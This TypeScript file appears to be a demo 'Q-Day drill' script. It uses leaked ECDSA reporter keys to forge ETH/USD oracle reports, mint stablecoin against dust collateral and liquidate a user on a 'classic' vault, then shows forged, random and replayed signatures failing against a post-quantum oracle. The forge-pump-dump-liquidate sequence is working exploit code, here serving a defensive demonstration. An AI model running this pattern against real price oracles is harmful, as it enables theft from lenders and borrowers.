/**
 * attack: the Q-Day drill. The attacker (role idx 10) holds the reporters' LEAKED secp256k1 keys
 * (docs/LEAKED_KEYS.md; falls back to deriving them from the demo mnemonic — same keys).
 *
 *  (a) Classic twin (ecrecover):            expected: SUCCEEDS
 *      A1 forge ETH = $10,000,000 report  -> ClassicAggregator.transmit
 *      A2 deposit a dust of fETH, mint the max qUSD-classic
 *      A3 forge ETH = $1 report
 *      A4 liquidate Alice on the classic vault with the minted qUSD-classic
 *  (b) Oraqle (ML-DSA-87 via pqcVerify):    expected: ALL REVERT
 *      B1 ECDSA-only signatures from the leaked keys
 *      B2 well-formed ML-DSA-87 signatures from the attacker's own key
 *      B3 random 4627-byte "signatures"
 *      B4 real reporter signatures replayed for another round / another feed
 *      B5 try to liquidate Alice on the Oraqle vault
 *
 * Writes <deployments dir>/attack-log.json (dashboard Q-Day Lab timeline).
 *   npm run attack                    send real txs (reverting attempts too, so they have tx hashes)
 *   npm run attack -- --simulate-only eth_call every step (no gas; state does not advance between steps)
 *   flags: --collateral 0.01 (fETH dust for A2) --skip-classic --skip-oraqle
 */
import { existsSync, mkdirSync, readFileSync, writeFileSync } from "node:fs";
import { dirname, resolve } from "node:path";
import { bytesToHex, decodeFunctionData, parseUnits, type Address, type Hex } from "viem";
import { privateKeyToAccount, type PrivateKeyAccount } from "viem/accounts";
import { generatePqcKeypair } from "@qorechain/sdk";
import { randomBytes } from "node:crypto";
import { role } from "../src/accounts.js";
import { CLASSIC_ABI, ERC20_ABI, ORAQLE_ABI, VAULT_ABI } from "../src/abi.js";
import { EXPLORER_TX, FEED_IDS, REPO_DIR, deploymentsPath, loadDeployments, requireAddr, type FeedName } from "../src/config.js";
import { publicClient, sendContract, type SendResult } from "../src/evm.js";
import { mldsaSign, observationMessage, signClassic } from "../src/message.js";
import { ensureWindow } from "../src/window.js";
import { formatPrice } from "../src/sources.js";

const argv = process.argv.slice(2);
const flag = (n: string) => argv.includes(`--${n}`);
const opt = (n: string, d: string) => { const i = argv.indexOf(`--${n}`); return i >= 0 ? argv[i + 1] : d; };
const SIM = flag("simulate-only") || flag("dry-run");
const FETH = "0x02292293c13880a26242690eb70a0e42B8E91c28" as Address;

interface LogEntry {
  id: string; twin: "classic" | "oraqle"; title: string; action: string; expected: "success" | "revert";
  result: "success" | "reverted" | "refused" | "skipped"; reason?: string; txHash?: Hex; explorer?: string;
  gasUsed?: string; detail?: Record<string, unknown>; at: string; asExpected: boolean;
}
const log: LogEntry[] = [];

function record(e: Omit<LogEntry, "at" | "asExpected">) {
  const asExpected = e.result === "skipped" ? true : (e.expected === "success") === (e.result === "success");
  const full = { ...e, at: new Date().toISOString(), asExpected };
  log.push(full);
  const mark = e.result === "skipped" ? "·" : asExpected ? "✓" : "✗";
  console.log(`${mark} [${e.twin.padEnd(7)}] ${e.id} ${e.title}: ${e.result.toUpperCase()}${e.reason ? ` — ${e.reason}` : ""}${e.txHash ? `\n      ${EXPLORER_TX}${e.txHash}` : ""}`);
}

function leakedKeys(): Promise<PrivateKeyAccount[]> | PrivateKeyAccount[] {
  const f = resolve(REPO_DIR, "docs/LEAKED_KEYS.md");
  if (existsSync(f)) {
    const keys = [...readFileSync(f, "utf8").matchAll(/0x[0-9a-fA-F]{64}\b/g)].map((m) => m[0] as Hex);
    if (keys.length >= 5) { console.log(`leaked keys: ${keys.length} from docs/LEAKED_KEYS.md`); return keys.slice(0, 5).map((k) => privateKeyToAccount(k)); }
  }
  console.log("leaked keys: derived from the demo mnemonic (HD 2..6) — identical to docs/LEAKED_KEYS.md");
  return Promise.all([0, 1, 2, 3, 4].map(async (i) => (await role(`R${i}` as never)).evm));
}

function outcome(r: SendResult): Pick<LogEntry, "result" | "reason" | "txHash" | "explorer" | "gasUsed"> {
  if (r.refusal) return { result: "refused", reason: `EVM window refusal: ${r.refusal}`, txHash: r.hash };
  return {
    result: r.ok ? "success" : "reverted",
    reason: r.ok ? (SIM ? "eth_call succeeded" : undefined) : r.reason ?? r.error,
    txHash: r.hash, explorer: r.hash ? EXPLORER_TX + r.hash : undefined, gasUsed: r.gasUsed?.toString(),
  };
}

async function main() {
  const d = loadDeployments() as Record<string, unknown>;
  const oracle = requireAddr(d as never, "OraqleAggregator");
  const classic = requireAddr(d as never, "ClassicAggregator");
  const vault = d.QVault as Address | undefined;
  const cvault = d.QVaultClassic as Address | undefined;
  const collateral = ((d.collateral as string) ?? FETH) as Address;
  const attacker = await role("attacker");
  const alice = await role("alice");
  const leaked = await leakedKeys();
  const chainId = await publicClient.getChainId();
  const feed: FeedName = "ETH/USD";
  console.log(`attacker ${attacker.acc.evm}  ${SIM ? "[SIMULATE ONLY]" : "[LIVE]"}\n`);

  const send = (address: Address, abi: unknown, functionName: string, args: readonly unknown[], expectRevert: boolean) =>
    sendContract({ account: attacker.evm, address, abi: abi as never, functionName, args, dryRun: SIM, skipSimulate: !SIM && expectRevert, gas: expectRevert && !SIM ? 3_000_000n : undefined });

  if (!SIM) {
    const targets = [oracle, classic, vault, cvault, collateral, d.qusd, d.classicQusd].filter((x): x is string => typeof x === "string");
    await ensureWindow(attacker.acc, { targets, maxTxs: 30n });
  }
  const now = async () => (await publicClient.getBlock()).timestamp - 2n;

  // ---------------------------------------------------------------- (a) classic twin
  if (!flag("skip-classic")) {
    const forge = async (price: bigint) => {
      const [rid] = (await publicClient.readContract({ address: classic, abi: CLASSIC_ABI, functionName: "latestRound", args: [FEED_IDS[feed]] })) as readonly [bigint, bigint, bigint];
      const roundId = rid + 1n; const observedAt = await now();
      const obs = await Promise.all(leaked.map(async (k, i) => ({ reporterIndex: i, price, observedAt, signature: await signClassic(k, { chainId, aggregator: classic, feedId: FEED_IDS[feed], roundId, price, observedAt }) })));
      return { roundId, obs };
    };
    const pump = await forge(1_000_000_000_000_000n); // $10,000,000
    record({ id: "A1", twin: "classic", title: "forge ETH/USD = $10,000,000 with 5 leaked ECDSA keys", action: "ClassicAggregator.transmit", expected: "success",
      ...outcome(await send(classic, CLASSIC_ABI, "transmit", [FEED_IDS[feed], pump.roundId, pump.obs], false)), detail: { roundId: pump.roundId.toString(), price: "10000000" } });
    if (log.at(-1)!.result !== "success") console.log("      hint: if ecrecover failed for PQ-registered reporters, their windows must list ClassicAggregator (npm run window -- --reporters-consent)");

    if (cvault) {
      const dust = parseUnits(opt("collateral", "0.01"), 18);
      const bal = (await publicClient.readContract({ address: collateral, abi: ERC20_ABI, functionName: "balanceOf", args: [attacker.evm.address] })) as bigint;
      if (bal < dust) {
        record({ id: "A2", twin: "classic", title: "mint max qUSD-classic against fETH dust", action: "QVault.deposit+mint", expected: "success", result: "skipped", reason: `attacker holds ${bal} fETH wei < ${dust}` });
      } else {
        await send(collateral, ERC20_ABI, "approve", [cvault, dust], false);
        await send(cvault, VAULT_ABI, "deposit", [dust], false);
        const max = (await publicClient.readContract({ address: cvault, abi: VAULT_ABI, functionName: "maxMintable", args: [attacker.evm.address] })) as bigint;
        record({ id: "A2", twin: "classic", title: `deposit ${opt("collateral", "0.01")} fETH, mint ${Number(max) / 1e18} qUSD-classic`, action: "QVault.mint", expected: "success",
          ...outcome(await send(cvault, VAULT_ABI, "mint", [max], false)), detail: { minted: max.toString() } });
      }
    }
    const dump = await forge(100_000_000n); // $1
    record({ id: "A3", twin: "classic", title: "forge ETH/USD = $1", action: "ClassicAggregator.transmit", expected: "success",
      ...outcome(await send(classic, CLASSIC_ABI, "transmit", [FEED_IDS[feed], dump.roundId, dump.obs], false)), detail: { roundId: dump.roundId.toString(), price: "1" } });
    if (cvault) {
      const [, debt] = (await publicClient.readContract({ address: cvault, abi: VAULT_ABI, functionName: "positionOf", args: [alice.evm.address] })) as readonly [bigint, bigint, bigint];
      if (debt === 0n) record({ id: "A4", twin: "classic", title: "liquidate Alice", action: "QVault.liquidate", expected: "success", result: "skipped", reason: "Alice has no classic-vault debt (open her position first)" });
      else record({ id: "A4", twin: "classic", title: "liquidate honest Alice at the fake $1 price", action: "QVault.liquidate", expected: "success",
        ...outcome(await send(cvault, VAULT_ABI, "liquidate", [alice.evm.address, debt], false)), detail: { aliceDebt: debt.toString() } });
    }
  }

  // ---------------------------------------------------------------- (b) Oraqle
  if (!flag("skip-oraqle")) {
    const [rid] = (await publicClient.readContract({ address: oracle, abi: ORAQLE_ABI, functionName: "latestRound", args: [FEED_IDS[feed]] })) as readonly [bigint, bigint, bigint];
    const roundId = rid + 1n; const price = 100_000_000n; const observedAt = await now();
    const fields = { chainId, aggregator: oracle, feedId: FEED_IDS[feed], roundId, price, observedAt };
    const tx = async (id: string, title: string, obs: unknown[], fid = FEED_IDS[feed], r = roundId, detail?: Record<string, unknown>) =>
      record({ id, twin: "oraqle", title, action: "OraqleAggregator.transmit", expected: "revert", ...outcome(await send(oracle, ORAQLE_ABI, "transmit", [fid, r, obs], true)), detail });

    const ecdsa = await Promise.all(leaked.map(async (k, i) => ({ reporterIndex: i, price, observedAt, signature: await signClassic(k, { ...fields }) })));
    await tx("B1", "ETH = $1 signed with the 5 leaked secp256k1 keys", ecdsa);

    const mine = generatePqcKeypair(); // attacker's own, well-formed ML-DSA-87 key
    const msg = observationMessage(fields);
    await tx("B2", "ETH = $1 with valid-looking ML-DSA-87 sigs from the attacker's key", [0, 1, 2, 3, 4].map((i) => ({ reporterIndex: i, price, observedAt, signature: mldsaSign(mine.secretKey, msg) })));
    await tx("B3", "ETH = $1 with random 4627-byte signatures", [0, 1, 2, 3, 4].map((i) => ({ reporterIndex: i, price, observedAt, signature: bytesToHex(randomBytes(4627)) })));

    // B4: replay real signatures from the last finalized round.
    const ev = (await publicClient.getContractEvents({ address: oracle, abi: ORAQLE_ABI, eventName: "RoundFinalized", fromBlock: ((bn) => (bn > 9_999n ? bn - 9_999n : 0n))(await publicClient.getBlockNumber()) }) // eth_getLogs range cap is 10k blocks
      .catch((e) => { console.log(`      (RoundFinalized lookup failed: ${String(e).split("\n")[0]})`); return []; })) as { transactionHash: Hex; args: { feedId?: Hex; roundId?: bigint } }[];
    const last = ev.at(-1);
    if (!last) {
      record({ id: "B4", twin: "oraqle", title: "replay real reporter signatures", action: "OraqleAggregator.transmit", expected: "revert", result: "skipped", reason: "no finalized round to replay yet" });
    } else {
      const t = await publicClient.getTransaction({ hash: last.transactionHash });
      const { args } = decodeFunctionData({ abi: ORAQLE_ABI, data: t.input });
      const [fid, rr, realObs] = args as unknown as [Hex, bigint, unknown[]];
      const otherFeed = fid.toLowerCase() === FEED_IDS["ETH/USD"].toLowerCase() ? FEED_IDS["BTC/USD"] : FEED_IDS["ETH/USD"];
      const [orid] = (await publicClient.readContract({ address: oracle, abi: ORAQLE_ABI, functionName: "latestRound", args: [otherFeed] })) as readonly [bigint, bigint, bigint];
      const [frid] = (await publicClient.readContract({ address: oracle, abi: ORAQLE_ABI, functionName: "latestRound", args: [fid] })) as readonly [bigint, bigint, bigint];
      await tx("B4a", `replay round ${rr}'s real signatures as the next round`, realObs, fid, frid + 1n, { replayedFrom: last.transactionHash });
      await tx("B4b", `replay round ${rr}'s real signatures on the other feed`, realObs, otherFeed, orid + 1n, { replayedFrom: last.transactionHash });
    }
    if (vault) {
      record({ id: "B5", twin: "oraqle", title: "liquidate Alice on the Oraqle vault", action: "QVault.liquidate", expected: "revert",
        ...outcome(await send(vault, VAULT_ABI, "liquidate", [alice.evm.address, 1n], true)) });
    }
    const [r2, p2] = (await publicClient.readContract({ address: oracle, abi: ORAQLE_ABI, functionName: "latestRound", args: [FEED_IDS[feed]] })) as readonly [bigint, bigint, bigint];
    console.log(`\nOraqle ETH/USD after the attack: round ${r2}, ${formatPrice(p2)} (unchanged by the attacker)`);
  }

  const dp = deploymentsPath();
  const dir = dp ? dirname(dp) : resolve(REPO_DIR, "deployments");
  mkdirSync(dir, { recursive: true });
  const file = resolve(dir, SIM ? "attack-log.simulated.json" : "attack-log.json");
  // A partial rerun (--skip-classic / --skip-oraqle) keeps the skipped twin's entries from the previous log.
  if ((flag("skip-classic") || flag("skip-oraqle")) && existsSync(file)) {
    const prev = (JSON.parse(readFileSync(file, "utf8")).entries ?? []) as typeof log;
    if (flag("skip-classic")) log.unshift(...prev.filter((e) => e.twin === "classic"));
    if (flag("skip-oraqle")) log.push(...prev.filter((e) => e.twin === "oraqle"));
  }
  writeFileSync(file, JSON.stringify({ chainId, generatedAt: new Date().toISOString(), mode: SIM ? "simulate" : "live", attacker: attacker.evm.address, oracle, classic, entries: log }, null, 2) + "\n");
  console.log(`\nwrote ${file}  (${log.filter((e) => e.asExpected).length}/${log.length} as expected)`);
}

main().catch((e) => { console.error(`error: ${e instanceof Error ? e.message : e}`); process.exitCode = 1; });
